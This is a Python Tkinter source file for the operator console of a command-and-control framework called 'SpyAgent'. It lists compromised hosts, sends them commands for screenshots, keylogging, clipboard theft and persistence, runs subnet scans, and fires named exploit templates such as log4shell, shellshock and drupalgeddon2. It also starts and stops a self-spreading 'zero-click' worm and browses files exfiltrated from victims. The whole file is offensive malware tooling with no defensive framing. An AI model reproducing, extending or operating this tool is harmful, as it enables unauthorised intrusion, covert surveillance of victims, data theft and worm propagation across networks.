#!/usr/bin/env python3
import os
import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import threading, json, time, sys, argparse

try:
    import requests
except ImportError:
    print("[!] pip install requests")
    sys.exit(1)

BG = "#0d1117"
BG2 = "#161b22"
BG3 = "#21262d"
FG = "#c9d1d9"
FG2 = "#8b949e"
ACCENT = "#58a6ff"
GREEN = "#3fb950"
DANGER = "#f85149"
WARN = "#d29922"
MONO = ("DejaVu Sans Mono", 10)
SANS = ("DejaVu Sans", 10)


class SpyAgentGUI:
    def __init__(self, root, c2, api_key=""):
        self.root = root
        self.c2 = c2.rstrip("/")
        self.api_key = api_key
        self.agents = {}
        self.selected = None
        self._stop_poll = False
        self._seen_tids = set()
        self._last_ids = set()
        self._history = []
        self._hist_idx = -1

        root.title("SpyAgent C2")
        root.geometry("1280x780")
        root.configure(bg=BG)
        root.minsize(1000, 640)
        self._setup_style()
        self._build()
        self._start_poll()
        root.protocol("WM_DELETE_WINDOW", self._close)

    def _headers(self):
        h = {}
        if self.api_key:
            h["X-API-Key"] = self.api_key
        return h

    def _setup_style(self):
        s = ttk.Style()
        for theme in ("clam", "alt", "default"):
            try:
                s.theme_use(theme)
                break
            except tk.TclError:
                continue
        s.configure("TFrame", background=BG)
        s.configure("TLabel", background=BG, foreground=FG, font=SANS)
        s.configure("TNotebook", background=BG, borderwidth=0)
        s.configure("TNotebook.Tab", background=BG2, foreground=FG2,
                    padding=(18, 8), borderwidth=0, font=SANS)
        s.map("TNotebook.Tab",
              background=[("selected", BG3)],
              foreground=[("selected", FG)])
        s.configure("Treeview", background=BG2, foreground=FG,
                    fieldbackground=BG2, borderwidth=0,
                    font=MONO, rowheight=26)
        s.configure("Treeview.Heading", background=BG3, foreground=FG,
                    font=("DejaVu Sans", 9, "bold"), relief="flat")
        s.map("Treeview",
              background=[("selected", ACCENT)],
              foreground=[("selected", "#000")])
        s.configure("TCombobox", fieldbackground=BG3, background=BG3,
                    foreground=FG, arrowcolor=FG, borderwidth=0)
        s.configure("Vertical.TScrollbar", background=BG3, troughcolor=BG2,
                    borderwidth=0, arrowcolor=FG)

    def _build(self):
        self._build_topbar()
        body = tk.Frame(self.root, bg=BG)
        body.pack(fill="both", expand=True)
        self._build_sidebar(body)
        self._build_main(body)

    def _build_topbar(self):
        top = tk.Frame(self.root, bg=BG2, height=48)
        top.pack(fill="x")
        top.pack_propagate(False)
        tk.Label(top, text="◆", bg=BG2, fg=ACCENT,
                 font=("DejaVu Sans", 16)).pack(side="left", padx=(16, 4))
        tk.Label(top, text="SPYAGENT", bg=BG2, fg=FG,
                 font=("DejaVu Sans", 13, "bold")).pack(side="left")
        tk.Label(top, text="  C2:", bg=BG2, fg=FG2,
                 font=("DejaVu Sans", 10)).pack(side="left")
        tk.Label(top, text=self.c2, bg=BG2, fg=ACCENT,
                 font=MONO).pack(side="left", padx=(4, 0))
        self.status_label = tk.Label(top, text="connecting",
                                     bg=BG2, fg=WARN, font=SANS)
        self.status_label.pack(side="right", padx=16)
        self.status_dot = tk.Label(top, text="●", bg=BG2, fg=WARN,
                                    font=("DejaVu Sans", 14))
        self.status_dot.pack(side="right")

    def _build_sidebar(self, parent):
        sb = tk.Frame(parent, bg=BG2, width=240)
        sb.pack(side="left", fill="y")
        sb.pack_propagate(False)
        tk.Label(sb, text="AGENTS", bg=BG2, fg=FG2,
                 font=("DejaVu Sans", 9, "bold")).pack(
            anchor="w", padx=16, pady=(16, 4))
        wrap = tk.Frame(sb, bg=BG2)
        wrap.pack(fill="both", expand=True, padx=4)
        canvas = tk.Canvas(wrap, bg=BG2, highlightthickness=0, width=224)
        scroll = ttk.Scrollbar(wrap, orient="vertical",
                                command=canvas.yview)
        self.agent_list = tk.Frame(canvas, bg=BG2)
        self.agent_list.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all")))
        canvas.create_window((0, 0), window=self.agent_list,
                              anchor="nw", width=224)
        canvas.configure(yscrollcommand=scroll.set)
        canvas.pack(side="left", fill="both", expand=True)
        scroll.pack(side="right", fill="y")
        self.count_label = tk.Label(sb, text="0 agents", bg=BG2, fg=FG2,
                                     font=("DejaVu Sans", 8))
        self.count_label.pack(side="bottom", anchor="w",
                               padx=16, pady=8)

    def _build_main(self, parent):
        right = tk.Frame(parent, bg=BG)
        right.pack(side="left", fill="both", expand=True)
        self.nb = ttk.Notebook(right)
        self.nb.pack(fill="both", expand=True, padx=8, pady=8)
        self.tab_agent = tk.Frame(self.nb, bg=BG)
        self.tab_scan = tk.Frame(self.nb, bg=BG)
        self.tab_exploit = tk.Frame(self.nb, bg=BG)
        self.tab_zc = tk.Frame(self.nb, bg=BG)
        self.tab_loot = tk.Frame(self.nb, bg=BG)
        self.nb.add(self.tab_agent, text="  Agent  ")
        self.nb.add(self.tab_scan, text="  Scan  ")
        self.nb.add(self.tab_exploit, text="  Exploit  ")
        self.nb.add(self.tab_zc, text="  ZeroClick  ")
        self.nb.add(self.tab_loot, text="  Loot  ")
        self._build_tab_agent()
        self._build_tab_scan()
        self._build_tab_exploit()
        self._build_tab_zc()
        self._build_tab_loot()

    def _btn(self, parent, text, cmd, bg=BG3, fg=FG, hover=ACCENT):
        b = tk.Button(parent, text=text, command=cmd, bg=bg, fg=fg,
                      relief="flat", padx=12, pady=5,
                      font=("DejaVu Sans", 9, "bold"),
                      cursor="hand2", activebackground=hover,
                      activeforeground="#000", borderwidth=0)
        b.bind("<Enter>", lambda e: b.config(bg=hover, fg="#000"))
        b.bind("<Leave>", lambda e: b.config(bg=bg, fg=fg))
        return b

    def _build_tab_agent(self):
        card = tk.Frame(self.tab_agent, bg=BG2, padx=16, pady=12)
        card.pack(fill="x", padx=8, pady=(8, 4))
        self.info_title = tk.Label(card, text="No agent selected",
                                     bg=BG2, fg=FG,
                                     font=("DejaVu Sans", 13, "bold"))
        self.info_title.pack(anchor="w")
        self.info_body = tk.Label(
            card, text="Click an agent on the left to inspect",
            bg=BG2, fg=FG2, justify="left", font=MONO)
        self.info_body.pack(anchor="w", pady=(6, 0))
        bar = tk.Frame(self.tab_agent, bg=BG)
        bar.pack(fill="x", padx=8, pady=6)
        self.cmd_entry = tk.Entry(bar, bg=BG3, fg=FG,
                                    insertbackground=FG, relief="flat",
                                    font=MONO, borderwidth=0)
        self.cmd_entry.pack(side="left", fill="x", expand=True,
                             ipady=8, padx=(0, 8))
        self.cmd_entry.bind("<Return>", lambda e: self._send_cmd())
        self.cmd_entry.bind("<Up>", self._history_prev)
        self.cmd_entry.bind("<Down>", self._history_next)
        self._btn(bar, "Send  ▸", self._send_cmd,
                  bg=ACCENT, fg="#000").pack(side="left")
        qa = tk.Frame(self.tab_agent, bg=BG)
        qa.pack(fill="x", padx=8, pady=(0, 6))
        for label, cmd in [("sysinfo", "sysinfo"), ("screen", "screen"),
                           ("keylog", "keylog start"), ("persist", "persist"),
                           ("clip", "clip"), ("kill", "kill")]:
            self._btn(qa, label,
                      lambda c=cmd: self._quick(c)).pack(side="left", padx=2)
        wrap = tk.Frame(self.tab_agent, bg=BG)
        wrap.pack(fill="both", expand=True, padx=8, pady=(0, 8))
        self.console = scrolledtext.ScrolledText(
            wrap, bg=BG2, fg=FG, insertbackground=FG,
            relief="flat", font=MONO, wrap="word",
            state="disabled", padx=12, pady=8, borderwidth=0)
        self.console.pack(fill="both", expand=True)
        for tag, color in [("ts", FG2), ("cmd", ACCENT),
                           ("out", FG), ("err", DANGER),
                           ("warn", WARN), ("ok", GREEN)]:
            self.console.tag_config(tag, foreground=color)

    def _build_tab_scan(self):
        top = tk.Frame(self.tab_scan, bg=BG)
        top.pack(fill="x", padx=8, pady=8)
        tk.Label(top, text="CIDR — scan 40 common ports",
                 bg=BG, fg=FG2,
                 font=("DejaVu Sans", 9)).pack(anchor="w")
        self.scan_cidr = tk.Entry(top, bg=BG3, fg=FG,
                                    insertbackground=FG, relief="flat",
                                    font=MONO, borderwidth=0)
        self.scan_cidr.insert(0, "10.0.0.0/24")
        self.scan_cidr.pack(fill="x", ipady=6, pady=(2, 8))
        self._btn(top, "▶ Run Scan", self._run_scan,
                  bg=ACCENT, fg="#000").pack(anchor="w")
        wrap = tk.Frame(self.tab_scan, bg=BG)
        wrap.pack(fill="both", expand=True, padx=8, pady=(8, 8))
        cols = ("ip", "port", "product", "version", "cve", "severity")
        self.scan_tree = ttk.Treeview(wrap, columns=cols, show="headings")
        for c in cols:
            self.scan_tree.heading(c, text=c.upper())
            self.scan_tree.column(c, width=110)
        self.scan_tree.column("ip", width=140)
        self.scan_tree.column("port", width=60)
        self.scan_tree.column("cve", width=160)
        scroll = ttk.Scrollbar(wrap, orient="vertical",
                                command=self.scan_tree.yview)
        self.scan_tree.configure(yscrollcommand=scroll.set)
        self.scan_tree.pack(side="left", fill="both", expand=True)
        scroll.pack(side="right", fill="y")
        self.scan_tree.bind("<Double-1>", self._on_scan_dblclick)
        hint = tk.Label(self.tab_scan,
                        text="Double-click a row to send it to Exploit tab",
                        bg=BG, fg=FG2,
                        font=("DejaVu Sans", 8))
        hint.pack(anchor="w", padx=8, pady=(0, 4))

    def _build_tab_exploit(self):
        top = tk.Frame(self.tab_exploit, bg=BG)
        top.pack(fill="x", padx=8, pady=8)
        row = tk.Frame(top, bg=BG)
        row.pack(fill="x")
        tk.Label(row, text="Target (ip:port)", bg=BG, fg=FG2,
                 font=("DejaVu Sans", 9)).pack(side="left", padx=(0, 8))
        self.exp_target = tk.Entry(row, bg=BG3, fg=FG,
                                     insertbackground=FG, relief="flat",
                                     font=MONO, width=24, borderwidth=0)
        self.exp_target.pack(side="left", ipady=6, padx=(0, 16))
        tk.Label(row, text="Template", bg=BG, fg=FG2,
                 font=("DejaVu Sans", 9)).pack(side="left", padx=(0, 8))
        self.exp_template = ttk.Combobox(row, width=28, state="readonly")
        self.exp_template["values"] = [
            "shellshock", "log4shell", "apache_traversal",
            "drupalgeddon2", "struts_ognl", "jenkins_rce",
            "tomcat_ghostcat", "tomcat_put", "redis_unauth",
            "mongo_unauth", "mysql_udf_rce", "pg_copy_program",
            "samba_usermap", "samba_is_known_pipe", "ssh_user_enum",
            "elastic_rce", "kibana_timelion", "confluence_ognl",
            "jira_ssti", "wp_thumbnail_rce", "wp_user_enum",
            "citrix_path_traversal", "fortinet_sslvpn_path",
            "pulse_file_read",
        ]
        self.exp_template.current(0)
        self.exp_template.pack(side="left", padx=(0, 16))
        self._btn(row, "⚡ Exploit", self._run_exploit,
                  bg=DANGER, fg="#fff").pack(side="left")
        self.exp_output = scrolledtext.ScrolledText(
            self.tab_exploit, bg=BG2, fg=FG, insertbackground=FG,
            relief="flat", font=MONO, wrap="word",
            state="disabled", padx=12, pady=8, borderwidth=0)
        self.exp_output.pack(fill="both", expand=True, padx=8, pady=(12, 8))
        for tag, color in [("ts", FG2), ("cmd", ACCENT),
                           ("out", FG), ("err", DANGER)]:
            self.exp_output.tag_config(tag, foreground=color)

    def _build_tab_zc(self):
        top = tk.Frame(self.tab_zc, bg=BG)
        top.pack(fill="x", padx=8, pady=(8, 4))
        tk.Label(top, text="Zero-Click Propagation",
                 bg=BG, fg=FG,
                 font=("DejaVu Sans", 12, "bold")).pack(anchor="w")
        tk.Label(top,
                 text="Autonomous worm: agent scans its local subnet, "
                      "exploits discovered CVEs, and deploys itself to "
                      "new hosts without user interaction.",
                 bg=BG, fg=FG2, font=("DejaVu Sans", 9),
                 wraplength=800, justify="left").pack(anchor="w", pady=(2, 12))
        btns = tk.Frame(top, bg=BG)
        btns.pack(fill="x")
        self._btn(btns, "▶ Start", lambda: self._zc("start"),
                  bg=GREEN, fg="#000").pack(side="left", padx=(0, 8))
        self._btn(btns, "■ Stop", lambda: self._zc("stop"),
                  bg=DANGER, fg="#fff").pack(side="left", padx=(0, 8))
        self._btn(btns, "📊 Stats",
                  lambda: self._zc("stats")).pack(side="left")
        self.zc_output = scrolledtext.ScrolledText(
            self.tab_zc, bg=BG2, fg=FG, insertbackground=FG,
            relief="flat", font=MONO, wrap="word",
            state="disabled", padx=12, pady=8, borderwidth=0)
        self.zc_output.pack(fill="both", expand=True, padx=8, pady=(12, 8))
        for tag, color in [("ts", FG2), ("cmd", ACCENT),
                           ("out", FG), ("err", DANGER)]:
            self.zc_output.tag_config(tag, foreground=color)

    def _build_tab_loot(self):
        top = tk.Frame(self.tab_loot, bg=BG)
        top.pack(fill="x", padx=8, pady=8)
        tk.Label(top, text="Exfiltrated files",
                 bg=BG, fg=FG,
                 font=("DejaVu Sans", 12, "bold")).pack(anchor="w")
        tk.Label(top, text="Files uploaded from the selected agent.",
                 bg=BG, fg=FG2,
                 font=("DejaVu Sans", 9)).pack(anchor="w", pady=(2, 8))
        self._btn(top, "↻ Refresh", self._refresh_loot).pack(anchor="w")
        wrap = tk.Frame(self.tab_loot, bg=BG)
        wrap.pack(fill="both", expand=True, padx=8, pady=(8, 8))
        cols = ("name", "size", "sha256", "time")
        self.loot_tree = ttk.Treeview(wrap, columns=cols, show="headings")
        for c in cols:
            self.loot_tree.heading(c, text=c.upper())
        self.loot_tree.column("name", width=260)
        self.loot_tree.column("size", width=100)
        self.loot_tree.column("sha256", width=180)
        self.loot_tree.column("time", width=180)
        scroll = ttk.Scrollbar(wrap, orient="vertical",
                                command=self.loot_tree.yview)
        self.loot_tree.configure(yscrollcommand=scroll.set)
        self.loot_tree.pack(side="left", fill="both", expand=True)
        scroll.pack(side="right", fill="y")

    def _start_poll(self):
        self._stop_poll = False
        threading.Thread(target=self._poll_loop, daemon=True).start()

    def _poll_loop(self):
        while not self._stop_poll:
            try:
                r = requests.get(f"{self.c2}/api/agents",
                                 headers=self._headers(), timeout=2)
                if r.status_code == 200:
                    self.root.after(0, self._on_agents, r.json())
                    self.root.after(0, self._set_status, True)
                else:
                    self.root.after(0, self._set_status, False)
            except Exception:
                self.root.after(0, self._set_status, False)
            if self.selected:
                try:
                    r = requests.get(f"{self.c2}/api/results",
                                     params={"aid": self.selected},
                                     headers=self._headers(), timeout=2)
                    if r.status_code == 200:
                        self.root.after(0, self._on_results, r.json())
                except Exception:
                    pass
            time.sleep(2)

    def _set_status(self, ok):
        self.status_dot.config(fg=GREEN if ok else DANGER)
        self.status_label.config(
            text="connected" if ok else "disconnected",
            fg=FG2 if ok else DANGER)

    def _on_agents(self, agents):
        self.agents = {a["id"]: a for a in agents}
        new_ids = set(self.agents.keys())
        if new_ids != self._last_ids:
            self._last_ids = new_ids
            self._rebuild_agents()
        else:
            self._update_dots()
        self.count_label.config(
            text=f"{len(self.agents)} agent" +
                 ("s" if len(self.agents) != 1 else ""))
        if self.selected in self.agents:
            self._update_info()

    def _rebuild_agents(self):
        for w in self.agent_list.winfo_children():
            w.destroy()
        for aid, a in self.agents.items():
            fr = tk.Frame(self.agent_list, bg=BG2, cursor="hand2")
            fr.pack(fill="x", pady=2)
            dot = tk.Label(fr, text="●", fg=GREEN, bg=BG2,
                           font=("DejaVu Sans", 12))
            dot.pack(side="left", padx=(8, 4))
            name = tk.Label(fr, text=a.get("host", aid)[:22],
                            fg=FG if aid != self.selected else ACCENT,
                            bg=BG2, font=("DejaVu Sans", 9),
                            anchor="w", cursor="hand2")
            name.pack(side="left", fill="x", expand=True)
            ip = tk.Label(fr, text=a.get("ip", ""), fg=FG2, bg=BG2,
                          font=("DejaVu Sans Mono", 8), cursor="hand2")
            ip.pack(side="right", padx=8)
            for w in (fr, dot, name, ip):
                w.bind("<Button-1>", lambda e, x=aid: self._select(x))
            fr._dot = dot
            fr._aid = aid
            fr._name = name

    def _update_dots(self):
        now = time.time()
        for fr in self.agent_list.winfo_children():
            aid = getattr(fr, "_aid", None)
            if not aid or aid not in self.agents:
                continue
            ago = now - self.agents[aid].get("last", 0)
            if ago < 60:
                fr._dot.config(fg=GREEN)
            elif ago < 300:
                fr._dot.config(fg=WARN)
            else:
                fr._dot.config(fg=DANGER)

    def _select(self, aid):
        self.selected = aid
        self._seen_tids = set()
        self.console.config(state="normal")
        self.console.delete("1.0", "end")
        self.console.config(state="disabled")
        self._update_info()
        self._rebuild_agents()
        try:
            r = requests.get(f"{self.c2}/api/results",
                             params={"aid": aid},
                             headers=self._headers(), timeout=3)
            if r.status_code == 200:
                self._on_results(r.json())
        except Exception:
            pass
        self._refresh_loot()

    def _update_info(self):
        if not self.selected or self.selected not in self.agents:
            return
        a = self.agents[self.selected]
        self.info_title.config(text=a.get("host", "?"))
        body = (
            f"  ID:        {a['id']}\n"
            f"  User:      {a.get('user', '?')}\n"
            f"  OS:        {a.get('os', '?')}\n"
            f"  IP:        {a.get('ip', '?')}\n"
            f"  Arch:      {a.get('arch', '?')}\n"
            f"  Interval:  {a.get('interval', 30)}s\n"
            f"  Loot:      {len(a.get('loot', []))} file(s)"
        )
        self.info_body.config(text=body)

    def _on_results(self, results):
        for res in results:
            tid = res.get("tid")
            if tid in self._seen_tids:
                continue
            self._seen_tids.add(tid)
            cmd = res.get("cmd", "")
            out = res.get("out", "")
            if cmd.startswith("scan "):
                self._handle_scan(out)
            elif cmd.startswith("exploit "):
                self._log(self.exp_output, out[:3000], "out")
            elif cmd.startswith("zeroclick"):
                self._log(self.zc_output, out[:3000], "out")
            else:
                self._log_cmd(cmd, out)

    def _log(self, widget, text, tag="out"):
        widget.config(state="normal")
        ts = time.strftime("%H:%M:%S")
        widget.insert("end", f"[{ts}] ", "ts")
        widget.insert("end", text + "\n", tag)
        widget.see("end")
        widget.config(state="disabled")

    def _log_cmd(self, cmd, out):
        self.console.config(state="normal")
        ts = time.strftime("%H:%M:%S")
        self.console.insert("end", f"[{ts}] ", "ts")
        self.console.insert("end", f"▸ {cmd}\n", "cmd")
        self.console.insert("end", out[:3000] + "\n", "out")
        self.console.see("end")
        self.console.config(state="disabled")

    def _handle_scan(self, out):
        try:
            data = json.loads(out)
        except Exception:
            self._log_cmd("scan", "(parse error, output truncated)")
            return
        if not isinstance(data, list):
            return
        for item in data:
            cves = item.get("cves") or []
            if cves:
                for cve in cves:
                    self.scan_tree.insert("", "end", values=(
                        item.get("ip", ""), item.get("port", ""),
                        item.get("product") or "-",
                        item.get("version") or "-",
                        cve.get("cve", ""), cve.get("severity", "")))
            else:
                self.scan_tree.insert("", "end", values=(
                    item.get("ip", ""), item.get("port", ""),
                    item.get("product") or "-",
                    item.get("version") or "-", "-", "-"))
        self.nb.select(self.tab_scan)

    def _on_scan_dblclick(self, _event):
        sel = self.scan_tree.selection()
        if not sel:
            return
        vals = self.scan_tree.item(sel[0], "values")
        if vals:
            self.exp_target.delete(0, "end")
            self.exp_target.insert(0, f"{vals[0]}:{vals[1]}")
            self.nb.select(self.tab_exploit)

    def _run_scan(self):
        if not self._require_agent():
            return
        cidr = self.scan_cidr.get().strip()
        if not cidr:
            return
        for i in self.scan_tree.get_children():
            self.scan_tree.delete(i)
        self._post_task(f"scan {cidr}")
        self._log_cmd(f"scan {cidr}", "scan queued — results will appear")

    def _run_exploit(self):
        if not self._require_agent():
            return
        target = self.exp_target.get().strip()
        template = self.exp_template.get().strip()
        if not target or not template:
            return
        self._post_task(f"exploit {target} {template}")
        self._log(self.exp_output, f"▸ exploit {target} {template}", "cmd")

    def _zc(self, action):
        if not self._require_agent():
            return
        self._post_task(f"zeroclick {action}")
        self._log(self.zc_output, f"▸ zeroclick {action}", "cmd")

    def _send_cmd(self):
        cmd = self.cmd_entry.get().strip()
        if not cmd or not self._require_agent():
            return
        self._history.append(cmd)
        self._hist_idx = -1
        self.cmd_entry.delete(0, "end")
        self._post_task(cmd)

    def _quick(self, cmd):
        if not self._require_agent():
            return
        self._post_task(cmd)

    def _post_task(self, cmd):
        try:
            r = requests.post(f"{self.c2}/api/task",
                              json={"id": self.selected, "cmd": cmd},
                              headers=self._headers(), timeout=3)
            if r.status_code != 200:
                self._log_cmd(cmd, f"error: HTTP {r.status_code}")
        except Exception as e:
            self._log_cmd(cmd, f"error: {e}")

    def _require_agent(self):
        if not self.selected:
            messagebox.showwarning("No agent",
                                    "Select an agent first.")
            return False
        return True

    def _refresh_loot(self):
        if not self.selected:
            return
        try:
            r = requests.get(f"{self.c2}/api/loot",
                             params={"aid": self.selected},
                             headers=self._headers(), timeout=3)
            if r.status_code == 200:
                loot = r.json()
                for i in self.loot_tree.get_children():
                    self.loot_tree.delete(i)
                for item in loot:
                    ts = time.strftime(
                        "%Y-%m-%d %H:%M:%S",
                        time.localtime(item.get("t", 0)))
                    self.loot_tree.insert("", "end", values=(
                        item.get("name", "?"),
                        f"{item.get('size', 0):,} B",
                        item.get("sha256", "")[:16], ts))
        except Exception:
            pass

    def _history_prev(self, _e):
        if not self._history:
            return
        self._hist_idx = min(len(self._history) - 1,
                              self._hist_idx + 1)
        self.cmd_entry.delete(0, "end")
        self.cmd_entry.insert(0, self._history[-1 - self._hist_idx])

    def _history_next(self, _e):
        if not self._history:
            return
        self._hist_idx = max(-1, self._hist_idx - 1)
        self.cmd_entry.delete(0, "end")
        if self._hist_idx >= 0:
            self.cmd_entry.insert(0, self._history[-1 - self._hist_idx])

    def _close(self):
        self._stop_poll = True
        self.root.destroy()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--c2", default="http://127.0.0.1:8000")
    ap.add_argument("--api-key", default=os.environ.get("SPY_API_KEY", ""),
                    help="API key (or set SPY_API_KEY env, or read loot/.api_key)")
    args = ap.parse_args()

    api_key = args.api_key
    if not api_key:
        keyfile = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "loot", ".api_key")
        if os.path.exists(keyfile):
            api_key = open(keyfile).read().strip()
            print(f"[*] Using API key from {keyfile}")

    root = tk.Tk()
    try:
        root.tk.call("tk", "scaling", 1.0)
    except Exception:
        pass
    SpyAgentGUI(root, args.c2, api_key=api_key)
    root.mainloop()


if __name__ == "__main__":
    main()